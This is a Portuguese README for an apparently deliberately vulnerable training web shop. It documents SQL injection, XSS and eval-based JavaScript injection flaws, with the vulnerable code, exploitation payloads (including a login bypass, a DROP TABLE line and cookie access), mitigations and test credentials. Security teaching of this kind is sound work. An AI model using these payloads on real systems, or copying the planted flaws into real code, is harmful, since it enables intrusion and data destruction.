# Vulnerable Shop - Laboratório de Cibersegurança

**⚠️ AVISO IMPORTANTE: Este site é apenas para fins educacionais. Contém vulnerabilidades intencionais. Nunca use em produção ou em sistemas que não lhe pertencem!**

## Visão Geral

O Vulnerable Shop é uma aplicação web educacional de e-commerce desenvolvida especificamente para demonstrar e ensinar sobre vulnerabilidades de segurança comuns. Cada vulnerabilidade foi implementada intencionalmente com comentários explicativos para fins de aprendizado.

## Vulnerabilidades Implementadas

### 1. SQL Injection

**Localizações:**
- Campo de login (email e senha)
- Barra de busca de produtos

**Como Explorar:**

#### No Login:
```
Email: admin' OR '1'='1' --
Senha: qualquer coisa
```

#### Na Busca de Produtos:
```
' OR '1'='1
'; DROP TABLE products; --
' UNION SELECT * FROM users --
```

**Código Vulnerável:**
```typescript
// server/db.ts
const sql = `SELECT * FROM users WHERE email = '${email}' AND password = '${password}'`;
```

**Como Proteger:**
- Usar prepared statements / parameterized queries
- Implementar validação de entrada
- Usar ORM (Drizzle, Prisma, etc.)

---

### 2. Cross-Site Scripting (XSS)

#### 2.1 XSS Reflected

**Localização:** Página de busca (`/search`)

**Como Explorar:**
```
/search?q=<img src=x onerror="alert('XSS Reflected')">
/search?q=<script>alert('XSS')</script>
```

**Código Vulnerável:**
```typescript
// client/src/pages/Search.tsx
const searchQuery = params.get("q") || "";
return <div>Você pesquisou por: <strong>{searchQuery}</strong></div>
```

---

#### 2.2 XSS Stored

**Localização:** Reviews de produtos (`/product/:id`)

**Como Explorar:**
1. Aceda a um produto
2. Adicione um comentário com:
```html
<img src=x onerror="alert('XSS Stored')">
<script>alert('XSS Stored')</script>
<svg onload="alert('XSS Stored')">
```

**Código Vulnerável:**
```typescript
// client/src/pages/ProductDetail.tsx
<div dangerouslySetInnerHTML={{ __html: review.comment }} />
```

---

#### 2.3 XSS DOM

**Localização:** Página de perfil (`/profile`)

**Como Explorar:**
1. Faça login
2. Aceda a `/profile`
3. Na seção "Biografia", adicione:
```html
<img src=x onerror="alert('XSS DOM')">
<svg onload="alert('XSS DOM')">
```
4. Clique em "ATUALIZAR BIOGRAFIA"

**Código Vulnerável:**
```typescript
// client/src/pages/Profile.tsx
const bioElement = document.getElementById("user-bio-display");
bioElement.innerHTML = bio;  // Vulnerável!
```

---

### 3. JavaScript Injection

**Localização:** Painel de Administração (`/admin`)

**Como Explorar:**
1. Faça login com credenciais de admin
2. Aceda a `/admin`
3. No campo "Código JavaScript", execute:
```javascript
alert('JavaScript Injection')
fetch('/api/trpc/security.getLogs')
document.cookie
```

**Código Vulnerável:**
```typescript
// client/src/pages/AdminPanel.tsx
const result = eval(filterCode);  // MUITO VULNERÁVEL!
```

**Como Proteger:**
- Nunca usar `eval()` com dados do utilizador
- Usar `JSON.parse()` em vez de `eval()`
- Implementar sandboxes ou Web Workers

---

### 4. Content Security Policy (CSP) Bypass

**Política Atual (Vulnerável):**
```
Content-Security-Policy: default-src 'self' 'unsafe-inline'
```

**Problemas:**
- `'unsafe-inline'` permite JavaScript inline
- Permite execução de código injetado
- Contorna proteções de XSS

**Política Segura:**
```
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'
```

---

## Credenciais de Teste

```
Utilizador Normal:
Email: test@example.com
Senha: password123

Administrador:
Email: admin@example.com
Senha: admin123
```

## Estrutura do Projeto

```
vulnerable_shop/
├── client/
│   └── src/
│       ├── pages/
│       │   ├── Home.tsx              # Página inicial
│       │   ├── Products.tsx          # Catálogo com SQL Injection
│       │   ├── ProductDetail.tsx     # Detalhes com XSS Stored
│       │   ├── Search.tsx            # Busca com XSS Reflected
│       │   ├── Profile.tsx           # Perfil com XSS DOM
│       │   ├── Cart.tsx              # Carrinho de compras
│       │   ├── AdminPanel.tsx        # Admin com JS Injection
│       │   └── Documentation.tsx     # Guias de exploração
│       └── index.css                 # Tema retro-futurista
├── server/
│   ├── db.ts                         # Funções vulneráveis de BD
│   └── routers.ts                    # Endpoints tRPC
├── drizzle/
│   └── schema.ts                     # Esquema de base de dados
└── seed-db.mjs                       # Script para popular BD
```

## Guia de Exploração Passo a Passo

### 1. SQL Injection no Login

1. Aceda à página inicial
2. Clique em "LOGIN"
3. Na página de login, tente:
   - Email: `admin' OR '1'='1' --`
   - Senha: `qualquer coisa`
4. Observe como consegue fazer login sem credenciais válidas

### 2. SQL Injection na Busca

1. Aceda a `/products`
2. Na barra de busca, tente:
   - `' OR '1'='1`
   - `'; DROP TABLE products; --`
3. Observe os resultados ou erros

### 3. XSS Reflected

1. Aceda a `/search?q=<img src=x onerror="alert('XSS')">`
2. Observe o alerta executado

### 4. XSS Stored

1. Faça login com `test@example.com`
2. Aceda a um produto
3. Adicione um review com: `<img src=x onerror="alert('XSS Stored')">`
4. Observe o alerta executado para todos os utilizadores

### 5. XSS DOM

1. Faça login
2. Aceda a `/profile`
3. Na seção "Biografia", adicione: `<img src=x onerror="alert('XSS DOM')">`
4. Clique em "ATUALIZAR BIOGRAFIA"
5. Observe o alerta executado

### 6. JavaScript Injection

1. Faça login com `admin@example.com`
2. Aceda a `/admin`
3. No campo "Código JavaScript", execute: `alert('JS Injection')`
4. Observe o alerta executado

## Recursos de Aprendizado

### Documentação Integrada
- Aceda a `/docs` para ver guias completos de cada vulnerabilidade

### Recursos Externos
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [CWE/SANS Top 25](https://cwe.mitre.org/top25/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [HackTheBox](https://www.hackthebox.com/)
- [TryHackMe](https://tryhackme.com/)

## Tecnologias Utilizadas

- **Frontend:** React 19, Tailwind CSS 4, TypeScript
- **Backend:** Express, tRPC, Node.js
- **Base de Dados:** MySQL
- **ORM:** Drizzle
- **Autenticação:** OAuth Manus

## Notas Importantes

1. **Apenas para Educação:** Este site foi desenvolvido exclusivamente para fins educacionais
2. **Nunca em Produção:** Nunca implemente estas vulnerabilidades em aplicações reais
3. **Ambiente Isolado:** Use apenas em um ambiente de laboratório isolado
4. **Responsabilidade Legal:** O uso não autorizado de técnicas de hacking é ilegal

## Próximos Passos para Aprendizado

1. Compreenda cada vulnerabilidade em profundidade
2. Explore as técnicas de exploração
3. Estude as técnicas de mitigação
4. Pratique em ambientes seguros como HackTheBox ou TryHackMe
5. Aplique o conhecimento em auditorias de segurança autorizadas

## Suporte e Feedback

Para dúvidas ou sugestões sobre este laboratório educacional, consulte a documentação integrada no site.

---

**Desenvolvido para fins educacionais - Laboratório de Cibersegurança**
